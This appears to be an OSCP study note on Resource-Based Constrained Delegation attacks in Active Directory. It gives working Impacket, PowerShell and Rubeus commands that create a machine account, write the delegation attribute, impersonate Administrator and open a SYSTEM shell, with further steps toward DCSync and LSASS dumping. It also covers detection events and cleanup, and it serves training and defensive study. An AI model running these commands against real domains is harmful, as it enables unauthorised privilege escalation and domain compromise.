# Resource-Based Constrained Delegation (RBCD)

## When

You have **write access on a computer object** — `GenericWrite`, `GenericAll`, `WriteProperty` on `msDS-AllowedToActOnBehalfOfOtherIdentity`, or `WriteDACL` first — and you control **an account with an SPN**. BloodHound shows it as the `AllowedToAct` edge on the computer node.

You also land here when the write is on the **DC's** computer object: the same primitive then yields a ticket for `ldap/<dc>`, and from there DCSync.

## Goal

Turn "write on one attribute of one computer" into a Kerberos service ticket **as any user you name** — typically `Administrator` — for that machine. No password of the target, no Domain Admin, no `SeEnableDelegationPrivilege`.

## How it works

The permission lives on the **resource**, not on the delegating account. That is the whole difference from classic constrained delegation:

```text
Constrained delegation   msDS-AllowedToDelegateTo            on the DELEGATING account
                         needs SeEnableDelegationPrivilege (Domain Admin)

RBCD                     msDS-AllowedToActOnBehalfOfOtherIdentity   on the TARGET computer
                         a plain write ACE on the target is enough
```

That attribute is a **security descriptor**: its DACL lists the SIDs allowed to act on behalf of other identities against this machine. Write an ACE for your account and the KDC will honour it.

The exchange, in order:

```text
1. S4U2Self    your account asks the KDC for a ticket to ITSELF, "on behalf of" Administrator
               → a service ticket whose PAC says Administrator
2. S4U2Proxy   your account presents that ticket and asks for a ticket to cifs/<target>
               → the KDC checks msDS-AllowedToActOnBehalfOfOtherIdentity on <target>,
                 finds your SID, and issues the ticket for Administrator to cifs/<target>
3. You use the ccache — the target sees a normal Kerberos logon as Administrator
```

> Step 1 only works because your account has an **SPN** (machine accounts get `HOST/<name>` automatically). A plain user without an SPN cannot do S4U2Self — that is why the attack creates a machine account.

> The intermediate S4U2Self ticket must be **forwardable**. It is, unless the impersonated user is in **Protected Users** or flagged *Account is sensitive and cannot be delegated* — then the KDC refuses, and `-force-forwardable` (Kerberos Bronze Bit, CVE-2020-17049) is the only way through, on unpatched DCs.

### Prerequisites

```text
1. Write on the TARGET computer object      GenericWrite / GenericAll / WriteProperty / WriteDACL
2. An account you control WITH AN SPN       machine account (MachineAccountQuota), or a computer account you own
3. LDAP on the DC                           389, or 636 with -method LDAPS
4. Clock skew < 5 min, target FQDN resolvable in /etc/hosts
```

> `ms-DS-MachineAccountQuota` defaults to **10**: any authenticated user can add 10 machine accounts. If it is 0, reuse a computer account you already own instead of creating one.

## Enumeration

### Can I write on the target?

```shell
impacket-dacledit -action read -target '<target>$' -dc-ip <dc-ip> <domain>/<user>:'<pass>'
```

> In BloodHound the same fact is the `AllowedToAct` edge. `WriteDACL` / `WriteOwner` also get you there in two steps — see [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/GPO Abuse|GPO Abuse]] for the same owneredit → dacledit pattern.

### BloodHound: every possible RBCD path

```cypher
MATCH q=(u)-[:GenericWrite|GenericAll|WriteDacl|
WriteOwner|Owns|WriteAccountRestrictions|AllowedToAct]->(:Computer) WHERE NOT
u.objectid ENDS WITH "-512" AND NOT
u.objectid ENDS WITH "-519" AND NOT
u.objectid ENDS WITH "-544" AND NOT
u.objectid ENDS WITH "-548" RETURN q
```

> All the edges that lead to RBCD in one query, on **every** computer — not only the ones on a shortest path. The `ENDS WITH` filters drop the principals that already write on every machine by design, so what is left is the misconfiguration:

```text
-512  Domain Admins          -544  Administrators (builtin)
-519  Enterprise Admins      -548  Account Operators
```

> `AllowedToAct` is RBCD already configured; `GenericWrite` / `GenericAll` / `WriteDacl` / `WriteOwner` / `Owns` / `WriteAccountRestrictions` on a computer are the write you need to set it up. In the graph, click the edge and read `AllowedToAct` in the node's *Outbound Object Control* to see the target before running the attack.

> Requires the *Cypher* tab of BloodHound CE (or the legacy *Raw Query*). Without the filters the query returns Domain Admins on every computer and buries the real paths.

### Is RBCD already configured? (existing backdoor)

```shell
impacket-rbcd -delegate-to '<target>$' -dc-ip <dc-ip> <domain>/<user>:'<pass>' -action read
```

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> \
  --query "(objectClass=computer)" "sAMAccountName msDS-AllowedToActOnBehalfOfOtherIdentity"
```

> A populated attribute on a machine you do not recognise is someone else's persistence — or a lab shortcut. `-action read` prints the SIDs and resolves them to names.

### Machine quota

```shell
nxc ldap <dc> -u <user> -p '<pass>' -d <domain> \
  --query "(objectClass=domain)" "ms-DS-MachineAccountQuota"
```

> `0` means no machine account for you: skip step 1 and use an account with an SPN you already control.

## Attacks

### 1. Create the machine account

```shell
impacket-addcomputer '<domain>/<user>:<pass>' -dc-ip <dc-ip> \
  -computer-name '<computer-name>' -computer-pass 'Password!1'
```

```shell
impacket-addcomputer '<domain>/<user>' -hashes :<ntlm> -dc-ip <dc-ip> \
  -computer-name 'agent' -computer-pass 'Password!1' -method LDAPS
```

> `-method LDAPS` when SAMR over SMB is blocked; `-method SAMR_LDAP` creates over SAMR and finalises the SPNs over LDAPS. The account is `agent$`: the tool appends the `$` itself.

> `User <user> machine quota exceeded!` → quota is 0. `doesn't have right to create a machine account` → the account is restricted; use an existing computer account.

### 2. Write RBCD on the target

```shell
impacket-rbcd -delegate-to '<target>$' -delegate-from '<attacker>$' \
  -action write -dc-ip <dc-ip> '<domain>/<user>:<pass>'
```

```text
[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] <attacker>$ can now impersonate users on <target>$ via S4U2Proxy
```

> `-delegate-to` is the **target** (resource), `-delegate-from` is **your** account. Both need the `$`. `-action write` is mandatory: the default action is `read`.

> Error 50 (`insufficientAccessRights`) → no write on that object. The edge is on a different node, or you need `WriteDACL` first.

From Windows, same write:

```powershell
Set-ADComputer -Identity '<target>$' -PrincipalsAllowedToDelegateToAccount '<attacker>$'
```

### 3. Request the ticket

```shell
impacket-getST -spn cifs/<target-fqdn> -impersonate Administrator \
  -dc-ip <dc-ip> '<domain>/<attacker>$:<pass>'
```

```text
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in <name>.ccache
```

```shell
export KRB5CCNAME=<name>.ccache
```

> The `$` must be quoted or the shell eats it: `'agent$'`, not `agent$`.

> `KDC_ERR_BADOPTION` → the SPN is wrong, or the S4U2Self ticket was not forwardable. `KDC_ERR_S_PRINCIPAL_UNKNOWN` → the account name is wrong (missing `$`) or the SPN is not registered on that host.

### 4. Use it

```shell
impacket-psexec -k -no-pass '<domain>/Administrator@<target-fqdn>'
impacket-wmiexec -k -no-pass '<domain>/Administrator@<target-fqdn>'
```

> **Hostname, not IP.** With an IP, Impacket falls back to NTLM and the ticket is never presented. Add the FQDN to `/etc/hosts`.

### Choosing the SPN

| SPN | Gives you |
| --- | --- |
| `cifs/<fqdn>` | SMB, shares, `psexec`, `smbexec` |
| `host/<fqdn>` | WMI, scheduled tasks, service creation |
| `http/<fqdn>` | WinRM, IIS with Windows auth |
| `ldap/<dc-fqdn>` | LDAP as the impersonated user → **DCSync** if it is a Domain Admin |

> One ticket, one SPN. If the operation needs another service on the **same host**, rewrite the sname instead of re-requesting: `-altservice host/<target-fqdn>`.

### From Windows (no Impacket)

```powershell
# machine account
Import-Module .\Powermad.ps1
New-MachineAccount -MachineAccount agent -Password $(ConvertTo-SecureString 'Megaman!1' -AsPlainText -Force)

# write the attribute, then S4U2Self + S4U2Proxy + inject in one call
.\Rubeus.exe s4u /user:'agent$' /rc4:<agent-ntlm> /impersonateuser:Administrator `
  /msdsspn:cifs/<target-fqdn> /ptt
klist
```

> `Rubeus s4u` accepts `/password:` instead of `/rc4:`. `/altservice:host,http` rewrites the service in the ticket, same as `-altservice`.

### 5. Clean up

```shell
impacket-rbcd -delegate-to '<target>$' -delegate-from '<attacker>$' -action remove -dc-ip <dc-ip> '<domain>/<user>:<pass>'
impacket-rbcd -delegate-to '<target>$' -action flush -dc-ip <dc-ip> '<domain>/<user>:<pass>'
```

> `remove` drops your ACE, `flush` empties the attribute. Deleting the machine account needs more rights than creating it — the creator cannot delete it by default. The attribute is the artefact that matters.

## Detection and opsec

```text
5136  directory service change   msDS-AllowedToActOnBehalfOfOtherIdentity written on a computer
4741  computer account created   the MachineAccountQuota account
4624  logon type 3              from <attacker>$ to the target, as the impersonated user
```

> The write itself is one LDAP modify: no process, no file, no service. What stands out is a machine account created minutes earlier by a user who never joins machines, and a logon as `Administrator` from a host that has no reason to authenticate there.

## Common mistakes

```text
Missing $ in -delegate-to / -delegate-from   → object not found
Unquoted agent$ in the shell                 → $ expands to nothing, principal unknown
Default -action read                         → nothing is written; add -action write
No write on the target                       → LDAP error 50, insufficientAccessRights
MachineAccountQuota = 0                      → create fails; reuse an owned computer account
Impersonating a Protected Users member       → S4U2Self not forwardable; -force-forwardable only on unpatched DCs
Connected by IP at psexec                    → NTLM fallback, ticket ignored
KRB5CCNAME not exported                      → -k -no-pass has no ticket
Clock skew > 5 min                           → KRB_AP_ERR_SKEW
Wrong SPN for the operation                  → cifs ticket cannot open WinRM; request http/ or use -altservice
Attribute left behind                        → persistence artefact and detection signal; flush it
```

## Next

| Finding | Go to |
| --- | --- |
| Ticket for `cifs/` | `psexec` / `wmiexec -k -no-pass`, then dump LSASS |
| Ticket for `ldap/<dc>` as a DA | [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync\|DCSync]] |
| SYSTEM on the target | read `proof.txt`, then move again |
| Need a machine account but quota is 0 | reuse a computer account, or check `AddKeyCredentialLink` → Shadow Credentials |
| Write on the object but no SPN account | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Hash\|Pass the Hash]] on the host first, or ADCS |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/Bloodhound|Bloodhound]] — the `AllowedToAct` edge
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]] — what to do with the ccache
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Silver Ticket|Silver Ticket]] — forge instead of delegate, when you have the service hash
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]] — relay to LDAP to write the attribute without credentials for the target
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/Impacket Tools|Impacket Tools]] — `addcomputer`, `rbcd`, `getST`
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Playbook]] — Step 3, the `AllowedToAct` row

## Seen in

- **Resourced** (PG Active Directory) — `L.Livingstone` had write on `RESOURCEDC$`; machine account `agent$` created with `addcomputer`, RBCD written on the DC, `getST -spn cifs/resourcedc.resourced.local -impersonate Administrator`, then `psexec -k -no-pass` → `nt authority\system`. [[OSCP/Proving Grounds/Active Directory/Resourced/exploit/RBCD Attack|RBCD Attack]]

## References

- https://medium.com/@offsecdeer/a-practical-guide-to-rbcd-exploitation-a3f1a47267d5
- https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd
- https://github.com/fortra/impacket/blob/master/examples/rbcd.py
- https://github.com/fortra/impacket/blob/master/examples/getST.py
- https://github.com/GhostPack/Rubeus
